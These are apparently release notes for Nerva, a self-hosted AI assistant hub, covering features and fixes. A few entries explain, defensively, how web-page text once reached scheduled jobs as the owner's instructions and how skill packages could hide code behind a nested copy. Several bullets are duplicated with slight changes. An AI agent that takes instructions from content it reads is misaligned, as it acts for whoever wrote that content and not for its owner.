- **A browser plan can answer a page's dialog, use a script and have the page looked at (H306, H538, H616).** A confirm, a prompt or "leave this page?" is answered only with the exact words on the card you approved; in a session it waits for you, and Operator shows it. A script either only reads, which Chrome itself enforces, or may change the page like a click. A picture of the visible page goes to the image model on this computer that the card names, never to a remote one, and is not kept. Guide: `docs/PLAYWRIGHT_OPERATOR.md`.
- **An agent can look at a picture by itself and answer a question about it (H311, H519).** It names a file in your folders, a web address or an image Nerva made, and can ask for a part of it, which is cut from the original so that small text stays sharp. A model that sees pictures looks itself; otherwise the image model on this computer answers. An image model elsewhere gets a picture only when you approve a card that names it, the picture and the question. `docs/INBOUND_MEDIA.md` says how to set it up.
- **The hub as a service you can control, on Linux, macOS and Windows (H016).** `nerva service` has `start`, `stop`, `restart`, `status` and `list` beside `install` and `uninstall`. On Windows it makes a task that starts the hub at your sign-in, without an administrator. A named profile gets a service of its own (`nerva -p work service install --port 8081 --now`). `nerva service status` names a restart loop, with how each start ended and what to do about it.
- **Start, check and stop the hub from the terminal (H042).** `nerva hub start` runs it in the background and returns when it is ready, or names why it did not start (`port_in_use`, `configuration_refused` and others, with `--json` for a program). `nerva hub status` tells a hub that starts, stops or hangs from none, and `nerva hub stop` lets it finish and ends it, on Linux, macOS and Windows alike. `--force` kills one that hangs, never another program that has its old process number. A scheduled job may not stop or restart its own hub this way either.
- `nerva doctor` runs again when a variable is set under both spellings with different values, which is one of the faults it is there to explain.
- Somebody who uses your hub with their own sign-in finds the shared facts also when many of your own messages match the question better. Those were left out of the answer before, and nothing took their place.
- The proxy that only your `.env` file names is used for the one file the hub fetches while it starts, the word list that counts tokens.
- **A conversation has its own address (H129).** On the Chat page, bookmark what you see: the address opens that conversation again after a refresh and in another browser where you are signed in, and says so when it was deleted. Cinema has an address too, and where an installation has several profiles the page title names the one you are in.
- **A browser can tell you when a reply is ready, when Nerva asks something or when an action waits for your decision (H181).** A click returns to that conversation or card, once. It is off until you turn it on under Settings → Personalisation, and a notification never approves or sends anything.
- **Watch your sub-agents and what they touch, and set how much each may use (H197, H608).** Agents → Sub-agents draws them as a tree. It says what each one is doing and lists the files it read, found by a search or asked to change, with what became of each request. Each can have limits for time, model turns and dollars, and the page shows what it used. One that does nothing is marked, or stopped when you choose that in Settings. One that was stopped at its time limit or in a stall can go on once.
- An example such as `https://user:API_KEY@example.com` is no longer taken for a sign-in and masked.
- **Your private things stay out of groups (H278).** When you mention the bot in a Telegram group, everyone there reads the answer. It is now written without your memory, calendar, mail, notes and project files; the tools and commands that would show them (`/sessions`, `/jobs`, `/usage` and others) ask you to come to a direct chat, and a group never joins the conversation your channels share. Your authority there is unchanged: `/stop`, `/status`, `/new` and the like work as before. `nerva inspect --as group-owner` shows what a group gets; `docs/FLAGS.md`, *Who reads the answer*, says how to allow more.
- `/model` in your Telegram chat shows a list to tap (H106): providers, pages of eight, the model in use marked, and one tap sets it for that conversation. A model that would send your messages off this machine asks once more, with the provider and the price. Asked which model it is, Nerva now names the one you chose for the conversation, not the one the local server holds.
- `/model` in your Telegram chat shows a list to tap (H106): providers, pages of eight, the model in use marked, and one tap sets it for that conversation. A model that would send your messages off this machine asks once more, with the provider and the price. Asked which model it is, Nerva now also names the one you chose for the conversation, not only the one the local server holds.
- **A manual with a page for each thing Nerva does (H575).** Under **Documentation**: what it does, an example, its limits, its settings with their shipped values, the version it describes and the tests that hold it. The page has a search over the manual and all guides, and a link from one document to another opens in place.
- **The documentation can be made into a site (H653):** `python scripts/build_docs.py` writes one folder per version, with a search, addresses that stay, `index.json` for programs and `llms.txt` for language models. It takes only the pages on a list and stops at a link into nothing or a text that looks private. The hub answers the same at `/api/help/index.json` and `/api/help/llms.txt`.
- The HM rows of `BACKLOG.md` follow the closure record: `python scripts/hermes_closure.py build` ticks a family's row when nothing of it is left and otherwise names the requirements that are, and those that wait for the owner. `build --check` fails when a row says something else.
- `scripts/backlog.py open --for agent|owner|decision` lists the open rows by who they wait for, `counts` gives the three numbers, and `tables list --for …` does the same for the tables. A row says it in its newest dated note; a row that waits for the owner links to its step in `docs/OWNER_TASKS.md`.
- **One update at a time, with proof of the restart (H013).** While Nerva updates, rolls back or repairs itself, a second try, also from another profile or in the terminal, is refused and told which process is at work. `nerva update status` and Settings → Restart and update say who asked for the restart, which start of Nerva answered, from which commit and when it was ready.
- **Choose the branch updates come from (H173).** `nerva update channel set <remote>/<branch>`, or Settings → Restart and update, asks with an approval card; an update, a rollback and `UPDATE.bat` keep to it. The live log ends with which version runs and offers to reload the page. In a clone without the whole history Nerva says that it does not know how many commits you are behind.
- **Check on your own bot that a voice note is understood and answered aloud (H071).** `nerva channels trial telegram --steps voice`, or **voice check** in the Channels panel, asks you for a voice note and says how it was heard, which engine spoke the answer and how the clip arrived, or which part failed. A voice note is now heard in the language you set for speech (`voice.stt_language`); it was always taken for Romanian.
- **A voice that can sound like a person needs your consent for that voice (H525).** Every voice is classed by what its engine can do. XTTS, ElevenLabs, Fish Audio, a Piper or Kokoro voice nobody published and a speech command nobody classified are spoken only after you approved a card for exactly that voice (Console → Admin → Support Voice); the list there keeps who gave and ended each consent and when. Another recording, model or program under the same name asks again. **After this update** a stock voice speaks in its place until you give the consent once, also when the switch for cloned voices was on. The standalone app in `apps/jarvis-os` asks for the same before it speaks in an ElevenLabs voice of your own.
- **Reminders understand the time as it is said in Romanian, and are never armed for a time you did not ask (H284).** "mâine la 9 seara" was armed for 09:00, and "diseară la 8", "poimâine la 9" and "pe 28 octombrie la 9" for every day. The part of the day, a date and "de luni până vineri" are now understood, in English too, and a phrase with a word that is not understood is refused instead of armed without it. "luni la 9" is asked back: once or every week. Reminders armed before keep the hour they were given: `/jobs` lists them.
- **With the language set to Romanian, the pages of Nerva are in Romanian (H284)**, from the console panels to the names of the settings, which the search finds by either name. So are the requests that wait for your approval, their Telegram cards, `/help`, and the answers of `/approve`, `/deny`, `/status`, `/stop`, `/queue`, `/new`, `/undo`, `/sessions`, `/approvals`, `/memory` and other everyday commands. What you type to confirm, and what is asked, refused or run, is the same in both languages. A sentence that comes from the hub or from a provider as it is, such as the reason of a refusal, and the answers of the rarer commands are still in English. In English nothing changes.
- **The time a job ran is told on your clock (H284)**, on the Jobs page, in `/jobs`, in conversations and in the `nerva` commands; it was written in UTC. `nerva kanban` tells the hour on your clock too. A goal that repeats and was approved with words such as "monday at 9" goes on as it was.
- An edit in an Excel file no longer leaves old results behind when one of its formulas is one Nerva cannot work out. What can be worked out is worked out again; the results that may rest on the edited cell and cannot are taken out, so that Excel or LibreOffice calculates them, and the rest stay.
- When a long conversation is compacted, its first messages stay word for word if you asked for that (**Protect first N turns from compression**), also after newer messages have pushed them out of the latest ones. Before, they were lost without any summary having read them.
- Nerva asks Ollama and LM Studio whether they answer at the addresses you set, not at the usual ones of this computer, and offers a restart only for the one on this computer.
- **See which of your keys still work (H290).** Connect → Integrations → State of your keys, and `nerva config env --credentials` in a terminal, say for each tool whether its key or sign-in is missing, set, working, expired, revoked or refused, and what to do about it. That is what the service last answered; looking asks no service and shows no value.
- What the microphone of the hub's computer recorded is deleted as soon as it has become text.
- A stored password that waits for the browser is not typed when the browser has gone to another site meanwhile.
- `nerva import plan` says `skipped` for a token that is already in the store, as `apply` would, and takes `--overwrite-tokens`.
- In `nerva chat` the model is told that its answer is read in a terminal, which shows plain text.
- Smaller repairs: a watch with a limit that is no number is refused instead of breaking the list, and a position too large to add up is not valued; a delayed quote says the time of the oldest one; the review of a change names files whose name git writes between quotes; a reply never ends with the note `[learn: …]` meant for Nerva; the page `/map` shows its figures as text only; a failure of your own endpoint leads to **Custom endpoints**; a note is not given to an agent that keeps failing; what a turn cost is counted once for the work it started; a news feed that nests thousands of entries is read at once.
- **Passwords and keys that older versions left in the data folder are gone from it (H495).** The first start after the update goes once through what was written before: old chats, boards, reports, exports and databases. A credential in them is masked, or encrypted where the text has to stay exact. A key that you once typed into a chat cannot be read out of the chat's file any more; a backup from before still has it.
- **Nerva Workspace keeps no password in the clear.** Questions, answers, reports and notes are kept with it masked; instructions and the text of documents with it encrypted; pages, exports and mails show it masked.
- **The hub fetches the token counter's vocabulary once (H281).** It used to come from the internet each time the computer had been started, past the declared proxy and also while everything had to stay local. It is kept in the data folder now, comes through the declared way out, and in strict local mode it is not fetched: tokens are then estimated.
- A short answer of LM Studio or Ollama whose stream ends without its last line is shown again instead of an error (H415). The keys of the two local model servers are kept from sandboxed code like the other provider keys (H382).
- **A plugin's own way to start the hub for its next job can be chosen (H459).** The setting `jobs.wake` refused every name but `off`, `computer` and `file`. It offers what a plugin registered now, and a chosen one whose plugin is missing is a problem on the Jobs page, not a silent `off`.
- **A plugin's own way to start the hub for its next job can be chosen (H459).** The setting `jobs.wake` refused every name but `off`, `computer` and `file`. It offers what a plugin registered now, and a chosen one whose plugin is missing is a problem on the Jobs page, not a silent `off`; the Settings page shows its name.
- **A hub that was started for a scheduled job ends on a busy computer too (H459).** The notices of its own health monitor ("CPU at 100%") counted as tasks that wait to run, so it could go on without an end.
- **On a Mac the timer for scheduled jobs works more than once (H459).** The hub that launchd had started for a job set the next time by taking its own launch agent out, which ended it before the job ran. It sets the next one under a second name now.
- **Give a task to Codex, Claude Code, Gemini CLI or another coding agent, on a copy of your project (H421).** You add the program and the hosts it may reach (`nerva outside add`, or Console → Build → Outside Agents); a chat can then ask for it, with one card for each start. It runs shut into a folder, without your keys, your home folder or Nerva's data, on Linux with bubblewrap. Its plan, tools and questions are in the run's transcript, its answer comes back into the chat, and its changes wait as one commit on a branch. Guide: `docs/OUTSIDE_AGENTS.md`.
- What waits for a quiet conversation (the answer of another hub, a finished helper, a background task) is told even while a page with that conversation is open and reading it.
- Stopping the hub no longer crashes when a message is still being saved at that moment.
- The model cards under Models now say how quickly each model answers in your chats: how long it takes to begin and how fast it writes. The numbers come from a built-in plugin, **Reply pace**, which hears when an answer begins and ends but never its words; you can switch it off under Plugins.
- Nerva works behind a proxy. Name it once in `NERVA_PROXY`, or let Nerva use the one your computer declares: cloud models, plugins, web search, MCP servers, Telegram, the browser and the programs Nerva starts all go through it. This computer and your home network never do. The network monitor says whether the proxy can read the traffic, and `nerva doctor` whether it answers. [`docs/PROXY.md`](docs/PROXY.md) explains it.
- On a computer that sets `HTTP_PROXY` for every program and no `NO_PROXY`, conversations with the local model were sent to that proxy. They now always stay on your computer or in your home network.
- A skill package can no longer hide its code behind a harmless copy of the skill in a folder inside it. What the Marketplace says a package may do or needs, and the check of its signature, now speak of the `SKILL.md` at the top of the package, the one Nerva loads. With `JARVIS_REQUIRE_SIGNED_SKILLS=1` a signed copy inside no longer lets the unsigned rest in. A ZIP without a `SKILL.md` at its top and with files beside the skill's folder is refused.
- A task from another agent gets an answer. You let an agent answer it as a guest, answer it yourself in a chat, or refuse it, and the peer fetches what became of it. A task for another Nerva is signed, waits for its owner, and its answer comes into the chat that asked ([docs/A2A_PEERS.md](docs/A2A_PEERS.md)).
- A task from another agent gets an answer. You let an agent answer it as a guest, answer it yourself in a chat, or refuse it; the peer fetches what became of it, or is told at an address you set, and can take the task back. What you ask of other agents comes back into the chat that asked, the answers of several together, and can be cancelled while it is open. Another Nerva gets signed tasks and answers when its owner has decided. `nerva peers` does all of it in the terminal ([docs/A2A_PEERS.md](docs/A2A_PEERS.md)).
- A script can send files, not only words: `nerva send --channel telegram -a outputs/report.pdf "the report"`, with no model call. Files go only to your own private chat with the bot and only from the folders Nerva may send from. When one may not leave, nothing is sent and the command says why; with the Action Kernel on, a file it leaves to you waits for your approval ([docs/INBOUND_MEDIA.md](docs/INBOUND_MEDIA.md)).
- One of your hubs can answer a chat of another one's bot, and a conversation can go on at another hub and come back. The hub that answers needs no bot token, a message is answered once however often it arrives, and a conversation is only ever open in one place ([docs/TWO_HUBS.md](docs/TWO_HUBS.md)).
- An approved plan can use a browser you are signed in to. `nerva browser attach` starts your Chrome with a profile that stays, or connects to one you started, and lends it to plans until you detach it. The card names the browser; take it over in the middle to sign in or answer a captcha, hand it back, and the plan goes on. A stop, a page outside the allowed sites or a browser that is gone ends the plan and says so ([docs/PLAYWRIGHT_OPERATOR.md](docs/PLAYWRIGHT_OPERATOR.md)).
- A room can live on two of your hubs: one holds it, the other keeps a copy over the signed link between them and takes it over when the first is gone. The way back is the same step, an old claim is refused wherever it arrives, and what only one hub had is kept in a room of its own ([docs/TWO_HUBS.md](docs/TWO_HUBS.md)). Rooms can be renamed, an answer in a room stopped, and the last message asked again.
- A skill's own Python scripts can run, each time with your approval, in a closed container that gets only the values and credential files you stored for that skill. The card names all of it, an edit after your approval stops the script, and the values are taken out of what it prints. It needs Docker.
- The daily cloud limit now holds for requests that run at the same time and for every request to a cloud model, not only for finished chat turns. Before a request leaves, Nerva sets aside the most it is expected to cost and refuses it, with both amounts in the reply, when that no longer fits; the provider's own counts then replace it. **With a limit set, two things change:** a request can be held while the day is still below the limit, and a model without a recorded price is refused at once instead of after its first call. **Daily spend** and the new `nerva usage` list each provider's requests at its own counts, what is not confirmed, and OpenRouter's own charges; **Check with OpenRouter** compares the day with what your key was charged.
- An approved skill can be offered to a GitHub repository as a pull request, from the Marketplace page or with `nerva skills publish`. Each repository, publication and rollback waits for your approval. Nerva shows whether the repository accepted or closed it, and a rollback returns the folder to exactly what it held before.
- What Nerva says a Claude message cost is what Anthropic's own token counts come to. Text Anthropic read from its prompt cache is counted at the lower rate and text it stored there at the higher one, in **Daily spend**, under each reply and toward the daily limit; before, the day and the limit counted all of it at the full price, and a reply whose text was stored showed no price. A long run of tool calls reads its earlier steps from the cache too. On **Integrations → In use now**, **check the cache discount** sends one meaningless text twice and shows both bills side by side.
- What Nerva says a Claude message cost is what Anthropic's own token counts come to. Text Anthropic read from its prompt cache is counted at the lower rate and text it stored there at the higher one, in **Daily spend**, under each reply and toward the daily limit; before, the day and the limit counted all of it at the full price, and a reply whose text was stored showed no price. A long run of tool calls reads its earlier steps from the cache too. When another vendor reports stored text and nobody recorded its price for that, the call counts as one without a full price, so a daily limit you set holds further cloud requests until the next UTC day. On **Integrations → In use now**, **check the cache discount** sends one meaningless text twice and shows both bills side by side.
- Other programs can ask Nerva's agents over MCP, and you decide which. **MCP servers → Let other programs ask Nerva**, or `nerva mcp inbound`, turns it on, picks the agents and makes a token for each program, with the settings to type into it. A token you take back is refused at once and after a restart. It is off as shipped, frigga, ultron and howard are not offered unless you name them, and no program can change the hub this way. There is a new guide: [docs/MCP_GUIDE.md](docs/MCP_GUIDE.md).
- An MCP server you allowed to ask you something, or to use your model, can now do so while no call runs. The question is a card in your inbox as before; a refusal, no answer in time and a broken connection each reach the server as what they are. When a server says that its tools changed, Nerva reads them again. A sign-in to an MCP server can use a page you published as your hub's identity instead of registering with each server (`nerva mcp identity`, [docs/MCP_CATALOG.md](docs/MCP_CATALOG.md#one-identity-for-every-server)).
- `nerva channels setup telegram` connects a Telegram bot from a terminal: it asks for the token, checks it with Telegram, stores it and starts the bot in the running hub, with no restart. The Channels page has **test** and **connect now**. A proxy can be set for Telegram alone (`TELEGRAM_PROXY`); the bot then uses it and never goes around it.
- Scheduled jobs can fire although no hub runs. With `jobs.wake` set to `computer`, the timer of Linux, macOS or Windows starts the hub shortly before its next job; it runs the job with all its checks and ends again when nothing is left to do. `file` leaves the start to another scheduler of yours.
- A model is told what your hub can do now, not everything the code knows. The image tool names the backends you set up with their models and options, the video tool the provider you chose, the browser tool the sites it may open, the file tools your size limit, delegation your limits, and memory whether it is on or you review its changes. What is not set up says so, so a turn is not spent on a call that would be refused.
- A variable written for an MCP server in the settings themselves (`env` in `mcp.servers`) is no longer left out without a word. When the hub starts it moves the value to the encrypted store, under that server only; what it cannot move keeps the server from starting, and the MCP page and `nerva mcp logs` name the variable and why.
- The key that opens Nerva's stored secrets can be kept in the computer's keychain: the login keychain of a Mac, the Credential Manager of Windows, GNOME Keyring or KWallet, or `pass`. Turn it on in Integrations or with `nerva secrets keychain on`; until then, and after `off`, the screens say that it is stored in plain text. A locked keychain never costs you the secrets, and a recovery key opens them on another computer. `nerva secrets move` takes provider and bot keys out of `.env` into the encrypted store ([docs/SECRET_SOURCES.md](docs/SECRET_SOURCES.md#the-key-to-what-nerva-stores)).
- A2A can have a port of its own (`NERVA_A2A_PORT`) that serves the agent card and the task route and nothing else of the hub, so you can let a peer in without putting the whole hub on the network. It answers other computers only when you name an address (`NERVA_A2A_HOST`) and at least one peer is allowed; **Mesh peers** shows the address in effect. **If your peers reach A2A over the network today, set `NERVA_A2A_HOST`:** a hub whose own port is on the network no longer offers A2A there by itself. An accepted task can no longer be sent again after many others: Nerva does not forget one while its signature is still good. See [A2A peers](docs/A2A_PEERS.md).
- A goal can come back: an `every: monday at 9` line in `/goal` or Company Room makes it a standing goal. Its card is approved once, a new run of the same steps and checks opens each time, and `/goal status`, `pause`, `resume` and `stop` look after it from the chat.
- Commands that keep running. An approved terminal command may go on in the background for a set time (a build, a server): the agent and you read its output as it comes, wait for it and stop it with everything it started, on the page **Background programs**, with `/processes` and `nerva processes`. Every start asks for approval, and a program ends, with what it started, at its limit, on a stop, on the emergency stop and with the hub. What a hub that was killed left running is ended when it starts again.
- `/verify start` starts a project's own server, records whether it answers on its port, and `/verify stop` ends it. A goal can start a program with a `run:` line: it waits for the end without spending a step, and only an exit code 0 counts as done.
- A refused change that repeats the key or password it was sent no longer leaves that text in the console's list of failed changes. The list still names the change and its status.
- A guest can have a key of its own for a model provider, a cloud voice or web search. You enter it under **Trust → guests' own keys**; that guest's messages then run on that account, never on yours or another guest's, and do not count toward your daily cloud limit.
- One clock for the owner. Dates and hours follow Settings → general → `timezone`, now any IANA zone, wherever the hub and the page run: before, a hub in a container took its nights, its day report, its spending month and the date it told the model from UTC, and a page showed each computer's own zone. The day report covers the whole day also when the clock changes. New calendar events use that zone. `TZ` no longer changes what the model is told.
- A guide for writing skills ([docs/SKILL_AUTHORING.md](docs/SKILL_AUTHORING.md), also in the app) whose every example is run by a test. Before a skill package is installed, the page says what it may do or needs, and what an update asks for that the installed version did not; a ZIP is read before it can be installed. A skill with code of its own that nobody approved now waits in Pending Skills instead of being left out without a word.
- A scheduled job no longer takes what a web page told it yesterday as your instruction today: its own earlier result is as trusted as the run that wrote it. A digest keeps its daily search, in the words of your instruction.
- A scheduled job leaves out the conversation that is open in Nerva when that conversation read a page, was imported or came from a channel. Before, a result continued in Chat could give its page's words to an unrelated job as yours.
- A daily reminder is sent once in the night the clock goes back, and once in the night it goes forward. A schedule for every hour follows real time. A job set between midnight and one o'clock no longer misses its next time after the clock goes forward; one for the first of the month left out April. A one-time reminder for the hour that comes twice also runs when the jobs are started by `POST /api/jobs/tick`; before, it never did.
- A model that ends without an answer no longer leaves an empty bubble in Chat. The hub says so, counts the turn as failed and keeps nothing of it as an answer, the same on the web, by voice and on a channel.
- A model that fails or ends without an answer is no longer taken for a result. "Rewrite with AI" leaves your note as it was instead of saving the failure message over it, a workflow step or crew member counts as failed, and an MCP client or a program with an API key gets an error instead of a normal reply.
- An administrator can pin an agent's fields: which models it may use, its tools, plugins, channel and name, and whether it is there at all. The pin beats `agents.yaml` and the owner's own changes, and the Agents panel names it. A pin of the log file's settings and of the work folder for code runs now also beats the owner's environment, and so does one of `JARVIS_LOG_REDACTION`, which came too late before.
- `JARVIS_AUTO_DEEP=0` in a `.env` file works. The hub read it before it opened the file.
- `/worktree prune` recognises a branch that was merged into your local main branch or merged as one commit, says on each line whether the work is merged, and `--branches` also lists and removes Nerva's merged branches that no worktree uses. It keeps a tree with files `git status` does not mention, and it keeps the branch of every tree that is not merged.
- Give an agent a picture on its page. The page and `nerva agents list` also show the folder of its persona, its description and how many skills it can use.
- Moving a Kanban board to another computer (`nerva kanban boards export` and `import`) leaves everything of the old computer behind, keeps what waits for what, never lands on a board or a file you have, and starts nothing by itself: a card that could run waits until you unblock it. The page now names the archive and the new board instead of `undefined`.
- A damaged search index no longer hides messages. The search reads the saved conversations, says that the index was damaged, and Nerva makes it again. `nerva doctor` shows the state of the chats' and the facts' index.
- A damaged index of the facts no longer refuses a fact you save, change or delete, no longer makes a new backup fail its check, and no longer stops an erase. An index that has every entry but finds none is noticed too, for the chats and the facts. Without the index, a search of the facts for several words finds them word by word.
- **Settings** finds a field by any words of its name or description, gives each setting an address of its own, and names the settings a save changed. An edit you take back is not sent.
- Choose what happens to the older messages of a long conversation under **Settings → Memory**: they become one summary, they stay word for word where they share words with your message, or they are left out. The next message uses the choice, `/context` names it, and `/model` says when a model that reads less at once would drop older messages.
- **Device sync** can send the skills you use on this hub to your other hubs without naming each one (`nerva sync used on`, off by default). It says for each installed skill whether it goes, why, and how often it was used and read.
- **Memory → What Nerva holds true** lists the facts Nerva learned, with their trust and source. Mark one right or wrong, correct it, or retract it after seeing what that changes. A conversation, a file or another user can no longer replace a fact you approved, corrected or marked right, or bring back one you retracted: the change waits for you. Another user who deletes an entity from the memory graph no longer ends what you said or confirmed about it. Two names for one person can be merged after a review. Search and long-term recall now include these facts. See [facts and trust](docs/memory-facts.md).
- **Backup** (create, download, upload and restore) works with the owner token sent as a header, with a signed-in browser session, with that session over plain HTTP where you set `JARVIS_ALLOW_INSECURE_SIGNIN=1`, and on the hub's own machine while the hub has no owner token. A browser with no file picker or page worker saves the archive with a one-use link. An upload (here or in **Files**) from a signed-in session no longer answers `csrf token missing or wrong`. From another device, the sign-in screen no longer covers the page while this browser keeps an owner token the hub accepts: **OWNER TOKEN · SIGN IN** in the corner opens it. Behind an HTTPS proxy listed in `JARVIS_TRUSTED_PROXIES`, a signed-in owner is no longer answered `rate limit exceeded` for the first minute.
- Chat can review and send images on hubs that require owner access. Local Ollama now accepts the reviewed request. Choose **Attach → Use previous image** for a follow-up while the image is available. The composer explains when to attach it again.
- In Workshop, select a flowchart node by its label and ID when names repeat. Review a proposed rename before applying it. Connections on the same line stay intact.
- Move one conversation between local profiles from Console → Sessions or the CLI. Review the placement before importing. Portable copies carry retained text, title, pin and archive state. Older text exports default to the archive. Repeating an import keeps the existing copy.

- Scheduled Jobs and `nerva jobs list` show the next registered run with its UTC offset and hub time zone. Paused jobs have no upcoming slot. The web panel checks again after the next slot.
- Local Ollama chat recognizes reasoning models listed under custom names when their catalog family is known. The primary request can use the existing reasoning budget even when the reply takes more than two minutes.

- Windows scanned invoice import can correct a malformed discount when two additional readings agree on the printed row and its arithmetic checks out. Verify signed quantities against the page.

- Workshop can download a working calculator as a single offline HTML file. It includes current input values, even unsaved ones. Reopening resets the calculator to those values.
- Workshop can reopen a pending review after a reload in the same tab while the local hub still has it. Select the changes again before accepting. Reviews expire after ten minutes or a hub restart.
- Local card generation can request a direct answer on compatible Ollama models and recover a misplaced calculator chart after full validation.

- Docket and Decision Inbox show the requested command or file edit before approval. Docket preserves spacing and flags details that need a full review.

- When a provider limits requests, Chat shows when you can try again, including the time zone. An early retry shows the same deadline. Nerva does not resend the message automatically.

- Opening Nerva no longer adds a blank startup conversation to the history list. The saved identity appears there after the first turn or a rename. Older entries stay visible.

- Expand a server in **Console → MCP Servers** to inspect its tools, read-only restrictions and connection scope. Pricing is marked unknown. After an interrupted update, **Restart / Update** identifies a local comparison when the fetch record is empty.
- Scanned invoices with discounts and returns can recover additional printed values when two readings agree. Check amounts against the original, especially on Windows.

- In **Console → Settings → Move a configuration**, choose stored settings by key or label, review selections across searches, and download only the checked values. The receiving profile previews changes before applying them. A Windows browser trial moved one setting between named profiles while leaving an excluded preference different; the approved procedure followed its separate review path. [Trial and limits](docs/benchmarks/2026-12-02-workshop-comparison.md#selective-profile-transfer).

- Run an explicitly selected skill with one agent. Chat stops when that agent cannot load the steps, reports a successful load only after including them in the prompt, and no longer asks for another lesson during reuse.

- Save an approved procedure from **Options → Skills**, reopen its steps for a reviewed rollback or propose a new copy for another agent. Safe mode tells you when review must wait for normal startup. The picker fits narrow screens and the review shows separate lines even when a file lacks its final newline.

- Reindex scanned orders to keep repeated two-line descriptions beside their quantities and amounts. Check product codes and unclear digits against the original.

- Open **Tokens and cost** under a chat reply to see its model call count, input, output, reported cache reads and cost estimate after reopening the conversation. Missing values remain unknown. Compatible local streams now request token counts.
- The Hermes comparison index gives every page a next step or a scope decision. Filter by review action to find the 329 proposed comparisons across 438 pages.

### Find interrupted sub-agents after restart

In Console → Sub Agents, choose **show retained jobs** to inspect the latest 50 jobs as an administrator. Open a transcript or result without claiming it. If a job says **lost**, check for changes it may already have made before starting it again.

### Keep scanned invoice amounts beside their products

Windows Workspace OCR can check damaged invoice amounts at two smaller render sizes. It also keeps an empty product code in its own column when the rest of the row aligns. Reindex the original scan to update search. Check codes, empty cells and totals against the page.

With local Tesseract OCR enabled, Workspace can recover rows split into separate columns when the final column includes a grand total. Two layouts must agree on the recovered fields. Reindex a retained scan to update search results. Check figures against the original page.

### Open Nerva Galaxy from Home

Galaxy search shows the folder of each matching note. Click a match or choose it with the arrow keys and Enter. Escape returns from the note to search. When the index refreshes, Galaxy keeps the highlighted path if it still matches. A slow file response can no longer replace the text of another open note. Copies with identical contents now appear at each indexed path while contributing only once to AI retrieval.

Open **Which notes are included?** below the note count to see why Galaxy filtered notes. The breakdown contains counts only. Galaxy checks a returning offline file again even if its size and modification time are unchanged.

Choose **Open Galaxy** or search for **Galaxy** with **Ctrl+K**. The connected Obsidian graph follows changes to the local index. The sidebar shows how many Markdown notes are indexed and filtered. When the vault disconnects, the graph clears and checks for reconnection. Even a brief interruption during a refresh now recovers when the same index returns. Setup stays accessible while you use Home.

### Edit a 3D model in the separate Workshop

Open **Artifacts → Open 3D workshop** or visit `/os/?studio=house`. **Edit with AI** can retry on the same local model when reasoning exhausted the first answer budget. Robot instructions distinguish the outer shell from the front housing. These edits change supported parameters of the existing models.

### Build a calculator in Visual Workshop

Choose **Interactive preview** and describe the inputs, calculation and chart. Change values locally and save them as a new version when ready. **Continue with AI** can include up to six earlier requests you select on that card. Try the proposed version, accept or reject it, and restore earlier versions from **History & review**. Saved values follow matching field IDs. Check any renamed fields. Setup stays available without covering the board.

### Schedule a Workspace report from a conversation

Open a private conversation, choose **Schedule a report from this conversation**, enter the instructions and select the documents. Your department can read the report. Leaving the selection empty lets the report use all eligible department and company documents. The scheduler never copies your chat history.

Open a completed run and choose **Continue in Assistant** to return to the original conversation. The report name and run number show which edition is attached to your questions. Clear it to ask an ordinary question. Other readers can continue in their own private conversations.

Workspace reports and questions that use a report as a source now request a direct answer from supported local Ollama models. This leaves the output budget available for the answer. Ordinary chat settings stay unchanged.

### Backup verification during first startup

A backup taken while settings are first being created can contain a database with no tables. Verification now flags that archive and prevents staging it for restore. Let startup finish and make a new backup.

### Delivery history

When two deliveries have the same timestamp, the most recently inserted receipt now appears first.

### Windows cleanup and command output

Chromium cleanup now coordinates with the background worker so both can finish without removing the same record twice. The backlog and ledger commands also handle a Windows pipe closing early when a reader stops after a few lines.

### Workshop review comments

When a card has open comments, Workshop asks the model to keep the existing format and check related calculations. Review the proposed lines before accepting them. The Romanian visual preset and Markdown version headings now display their characters correctly.

### Review learning proposals in Decisions

Open a suggested prompt or agent promotion from the Docket to review it in Decisions. New prompt proposals retain the full text up to the queue limit. Approval records the review. Save a prompt version in Prompt VC or activate the agent in Learning as a separate step. The optional model reviewer skips these proposals.

### Scanned invoice rows

Workspace now keeps quantities and prices together in more scanned tables. Windows WinRT handles compact rows, right-aligned amounts, group headings and gaps. When Tesseract reads numeric columns separately, Workspace can retry within the same page deadline. Choose **Reindex** for older scans. Verify decimal points, empty fields and product codes against the original.

### Workspace PDF citations

New answers cite the physical PDF page containing the passage, including on short scanned pages. For a PDF indexed before this fix, choose **Reindex** in Documents and ask the question again. Previously saved answers and reports keep their original citations.

### What changed for you — 2026-12-01

**A spatial workbench beyond chat (`/v2/workshop`)**
- Open **Build › Workshop** (`/v2/workshop`) — or click **Open in Workshop** from Artifacts and Quickbar — to work with Nerva on persistent multi-card spatial boards instead of a scrolling chat thread (`#1506`).
- Boards hold versioned cards (`diagram`, `data`, `markdown`, `code`, `checklist`, `note`) with **Context Lens** chips (Obsidian vault notes, workspace files, skills, sessions), **Style Presets** (`architect`, `visual`, `concise`, `audit`, `custom`), pure-SVG flowcharts, sortable KPI tables with SVG bar/line charts, side-by-side `v1..vN` version diffs with one-click rollback, inline margin comments compiled into targeted AI refinement turns, and a live Mission, Sub-agents & `H011` Checkpoint Diff strip.

**Full Windows 11 NTFS parity, PowerPoint `.pptx` editing & local video rendering**
- Signed provider selection and the provider package store (`#1448`), `nerva doctor --fix-acl` (`#1481`), governed scheduled Python scripts (`#1492`), the HUD `/v2` file browser (`#1493`), and `H011` file checkpoint history, payloads, restore (`#1496`) and HTTP diff preview (`#1506`) all run natively on Windows 11 NTFS with reparse-point refusal and explicit owner SDDL ACLs.
- Read (`#1475`), export, preview, upload (`#1489`, `#1495`), and surgically edit PowerPoint `.pptx` slide text (`#1494`) with zero new runtime dependencies, alongside native Windows 11 WinRT PDF OCR inside `OwnedJobProcess` containment (`#1487`), deterministic `.srt`/`.vtt` subtitle export + governed local `ffmpeg` video rendering (`#1497`), and local stdio MCP bridges for Blender and Godot (`#1482`).

**Surgical `file_patch`, hybrid BM25 recall, `@diff`, `/goal` graders & security hardening**
- Governed `file_patch` (`H304`, `#1500`) applies exact, whitespace-fuzzy, multi-hunk, or V4A patches inside `FileScope` (including `JARVIS_FILE_WRITE_ROOTS` / `NERVA_FILE_WRITE_ROOTS`, `#1499`) with post-edit `.py`/`.json` syntax checks and automatic snapshot capture.
